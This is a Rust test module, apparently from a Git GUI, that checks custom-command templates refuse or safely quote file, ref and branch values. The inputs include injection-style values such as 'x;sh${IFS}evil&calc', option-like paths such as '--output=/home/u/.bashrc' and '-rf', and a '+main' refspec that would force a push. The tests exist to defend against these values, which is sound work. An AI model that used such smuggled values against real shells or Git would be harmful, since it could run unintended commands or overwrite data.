        assert!(fill_ref("code ${file}", "main", "a\\b.txt", false).unwrap_err().contains("\\"));
        assert!(fill_ref("code ${file}", "main", "a\\b.txt", true).is_ok());
    }

    /// A value that starts with "-", "+" or "@" could pass for an option of the program (vim
    /// runs `+command`, gcc, javac and MSVC read options from `@file`), and so could a word of
    /// it: an unquoted placeholder splits at spaces, and cmd.exe also separates words at , and
    /// =. In sh a "~" at the start of a word stands for a home folder.
    #[test]
    fn shell_custom_commands_refuse_values_that_could_pass_for_an_option() {
        for windows in [false, true] {
            for (file, c) in [("-rf", '-'), ("--output=x.txt", '-'), ("-", '-'), ("a --exec=x", '-'), ("notes -v2.txt", '-'), ("+so.x.vim", '+'), ("a +so.x.vim", '+'), ("@opts", '@'), ("src/a @opts", '@')] {
                let e = fill_ref("vim ${file}", "main", file, windows).expect_err(file);
                assert!(e.contains("${file}") && (e.contains(&format!("\"{c}\"")) || e.contains(&format!("„{c}“"))) && says_not_run(&e), "{file}: {e}");
            }
            assert!(fill_ref("tool ${file}", "main", "a-b/c -d", windows).is_err());
            assert!(fill_ref("tool ${file}", "main", "a-b/c.txt", windows).is_ok());
            // "+main" is a valid branch name.
            assert!(fill("tool ${branch}", &vals("/r", "+main", "main", "", ""), windows).is_err());
        }
        // cmd.exe also separates words at , and = (its own commands and batch files read
        // "a,-x" as two arguments); sh does not.
        for value in ["origin/a,--force", "a=-x", "a,+so.x.vim", "x=@opts"] {
            let e = fill_ref("tool.bat ${ref}", value, "", true).expect_err(value);
            assert!(e.contains("${ref}") && says_not_run(&e), "{value}: {e}");
            assert_eq!(fill_ref("tool ${ref}", value, "", false).unwrap().line, format!("tool {value}"));
        }
        // In sh a "~" at the start of a word is a home folder; for cmd.exe it is a plain character.
        for file in ["~/.bashrc", "a ~/.bashrc", "~root/x"] {
            let e = fill_ref("rm ${file}", "main", file, false).expect_err(file);
            assert!(e.contains("${file}") && (e.contains("\"~\"") || e.contains("„~“")) && says_not_run(&e), "{file}: {e}");
            assert!(fill_ref("notepad ${file}", "main", file, true).is_ok(), "{file}");
        }
    }

    #[test]
    fn shell_custom_commands_accept_branch_names_and_paths() {
        for windows in [false, true] {
            for rf in ["feature/x-1", "release/1.2.0", "user@host-fix", "origin/feature/x-1", "v1.2+build", "a=b,c:d~e_f", "ünïcødé/分支"] {
                let r = fill_ref("open https://ci.example.com/b/${ref}", rf, "", windows).unwrap();
                assert_eq!(r.line, format!("open https://ci.example.com/b/{rf}"));
            }
            // "-", "+", "@" and "~" inside a word are plain characters.
            for file in ["src/a b/c.rs", "docs/Übersicht März.md", "Ärger/Größe ß.txt", "文档/说明.txt", ".github/workflows/release.yml", "src/routes/+page.svelte", "img/logo@2x.png", "C++/a+b.txt", "Mobile Documents/com~apple~CloudDocs/a.txt", "RICHI~1/a.txt"] {
                let r = fill_ref("code ${file}", "main", file, windows).unwrap();
                assert_eq!(r.line, format!("code {file}"));
            }
        }
        let r = fill("explorer ${repo}", &vals(r"C:\Users\Jürgen Müller\repo", "main", "", "", ""), true).unwrap();
        assert_eq!((r.program.as_str(), r.line.as_str()), ("cmd", r"explorer C:\Users\Jürgen Müller\repo"));
        let r = fill("code ${repo}/${file}", &vals("/home/jürgen müller/repo", "main", "", "", "docs/Übersicht März.md"), false).unwrap();
        assert_eq!(r.program, "sh");
        assert_eq!(r.args, ["-c", "code /home/jürgen müller/repo/docs/Übersicht März.md"]);
        // ${repo} is the user's own folder: the words in it are not checked ("OneDrive - Contoso").
        let repo = r"C:\Users\x\OneDrive - Contoso\repo";
        for (template, line) in [("explorer ${repo}", format!("explorer {repo}")), ("start \"\" \"${repo}\"", format!("start \"\" \"{repo}\""))] {
            assert_eq!(fill(template, &vals(repo, "main", "", "", ""), true).unwrap().line, line);
        }
        assert!(fill("open \"${repo}\"", &vals("/Users/x/OneDrive - Contoso/repo", "main", "", "", ""), false).is_ok());
        // Its characters and its start still count.
        assert!(fill("explorer ${repo}", &vals(r"C:\R&D\repo", "main", "", "", ""), true).is_err());
        assert!(fill("ls ${repo}", &vals("-x", "main", "", "", ""), false).is_err());
    }

    /// `git …` commands run without a shell: the template is split into arguments first and
    /// filled in after that, so each value stays one argument whatever it contains.
    #[test]
    fn git_custom_commands_keep_each_value_one_argument() {
        for windows in [false, true] {
            let r = fill_ref("git log --format=%h ${ref} -- ${file}", "x;sh${IFS}evil&calc", "a b\"c 'd.txt", windows).unwrap();
            assert_eq!(r.program, "git");
            assert_eq!(r.args, ["log", "--format=%h", "x;sh${IFS}evil&calc", "--", "a b\"c 'd.txt"]);
            let r = fill("git -C ${repo} status", &vals(r"C:\Users\Jane Doe\repo", "main", "", "", ""), windows).unwrap();
            assert_eq!(r.args, ["-C", r"C:\Users\Jane Doe\repo", "status"]);
            // The template's own quotes still group.
            let r = fill_ref("git commit -m \"fix ${ref} now\" --allow-empty", "feature/x", "", windows).unwrap();
            assert_eq!(r.args, ["commit", "-m", "fix feature/x now", "--allow-empty"]);
            // An empty value gives no argument, unless the template quotes it.
            assert_eq!(fill_ref("git log ${file} -1", "main", "", windows).unwrap().args, ["log", "-1"]);
            assert_eq!(fill_ref("git log \"${file}\" -1", "main", "", windows).unwrap().args, ["log", "", "-1"]);
            // The line shown is that list of arguments.
            let r = fill_ref("git log ${ref} -- ${file}", "x&calc", "a b.txt", windows).unwrap();
            assert_eq!(r.line, "git log \"x&calc\" -- \"a b.txt\"");
            assert_eq!(r.values, vec![("ref", "x&calc".to_string()), ("file", "a b.txt".to_string())]);
        }
        // Without placeholders the arguments are those of `catalog::split_args`.
        for s in ["log --oneline -5", "commit -m \"a b\" 'c d'", "  x  \"\"  ''  y\tz\n", "a\"b c\"d e'f", "unclosed \"x y"] {
            let args: Vec<String> = git_args(&template_parts(s, &[]), &[]).into_iter().map(|(a, _)| a).collect();
            assert_eq!(args, crate::catalog::split_args(s), "{s}");
        }
    }

    #[test]
    fn git_custom_commands_refuse_a_value_that_git_would_take_as_an_option() {
        let e = fill_ref("git log ${file}", "main", "--output=/home/u/.bashrc", false).unwrap_err();
        assert!(e.contains("${file}") && says_not_run(&e), "{e}");
        // Also when the value only starts the argument.
        assert!(fill_ref("git show ${file}:README", "main", "-p", false).is_err());
        assert!(fill_ref("git log \"${file}\"", "main", "-p", false).is_err());
        // After "--" Git reads only paths.
        assert_eq!(fill_ref("git log -- ${file}", "main", "--output=x", false).unwrap().args, ["log", "--", "--output=x"]);
        // A value inside an option of the template is that option's value.
        assert_eq!(fill_ref("git log --author=${ref}", "-x", "", false).unwrap().args, ["log", "--author=-x"]);
        // A refspec that starts with "+" forces the update: on a branch named "+main",
        // `git push origin ${branch}` would force-push main. Push reads refspecs after "--" too.
        for template in ["git push origin ${branch}", "git push origin -- ${branch}", "git fetch origin \"${branch}:${branch}\""] {
            let e = fill(template, &vals("/r", "+main", "", "", ""), false).unwrap_err();
            assert!(e.contains("${branch}") && (e.contains("\"+\"") || e.contains("„+“")) && says_not_run(&e), "{template}: {e}");
        }
        assert_eq!(fill_ref("git log -- ./${file}", "main", "+page.svelte", false).unwrap().args, ["log", "--", "./+page.svelte"]);
        assert_eq!(fill_ref("git log ${ref} -- src/routes/${file}", "v1.2+build", "+page.svelte", false).unwrap().args, ["log", "v1.2+build", "--", "src/routes/+page.svelte"]);
    }

    /// The confirmation shows `line`, and Run starts the job made from the same `CustomRun`:
    /// nothing is filled in again in between.
    #[test]
    fn a_custom_command_runs_exactly_what_was_shown() {
        let v = vals("/r", "main", "feature/x-1", "0123abcd", "docs/a b.md");
        for (template, windows) in [("code \"${file}\" ${ref}", false), ("code \"${file}\" ${ref}", true), ("git log ${ref} -- ${file}", false), ("git log ${ref} -- ${file}", true)] {
            let r = fill(template, &v, windows).unwrap();
            let job = r.clone().job();
            assert_eq!((job.title.as_str(), job.display.as_str(), job.cwd.clone()), ("Test", r.line.as_str(), Some(PathBuf::from("/r"))));
            assert_eq!((&job.program, &job.args), (&r.program, &r.args));
            match job.program.as_str() {
                "sh" => assert_eq!(job.args, ["-c", "code \"docs/a b.md\" feature/x-1"]),
                "cmd" => assert_eq!(job.args, ["/C", "\"code \"docs/a b.md\" feature/x-1\""]),
                _ => assert_eq!(job.args, ["log", "feature/x-1", "--", "docs/a b.md"]),
            }
            if job.program != "git" {
                assert_eq!(r.line, "code \"docs/a b.md\" feature/x-1");
            }
        }
    }

    /// On Windows the filled-in line reaches cmd.exe as written: the template's quotes keep a
    /// path with spaces together (cmd.exe does not know the \" of C programs).
    #[cfg(windows)]
    #[test]
    fn a_windows_shell_command_reaches_cmd_as_written() {
        let output = |template: &str| {
            let cc = CustomCmd { name: "Test".into(), command: template.into(), target: 0, confirm: false };
            let r = custom_run(&cc, &vals(".", "main", "feature/x-1", "", "a b.txt"), PathBuf::from("."), true).unwrap();
            let j = crate::git::start_job(1, r.job(), eframe::egui::Context::default());
            let t0 = std::time::Instant::now();
            while j.state() == crate::git::JobState::Running {
                assert!(t0.elapsed() < std::time::Duration::from_secs(20), "the command did not end");
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            assert_eq!(j.state(), crate::git::JobState::Done(0), "{}", j.output());
            j.output().trim().lines().last().unwrap_or("").to_string()
        };
        assert_eq!(output("echo \"${file}\""), "\"a b.txt\"");
        // The arguments the program gets.
        assert_eq!(output("\"git\" rev-parse --sq-quote \"${file}\" ${ref}"), "'a b.txt' 'feature/x-1'");
        // A command that is only the path of a program, with spaces and without quotes, runs
        // that program.
        let dir = std::env::temp_dir().join(format!("yagui custom {}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("hello.cmd"), "@echo hello from a folder with spaces\r\n").unwrap();
        let out = output(&dir.join("hello.cmd").display().to_string());
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(out, "hello from a folder with spaces");
    }
}
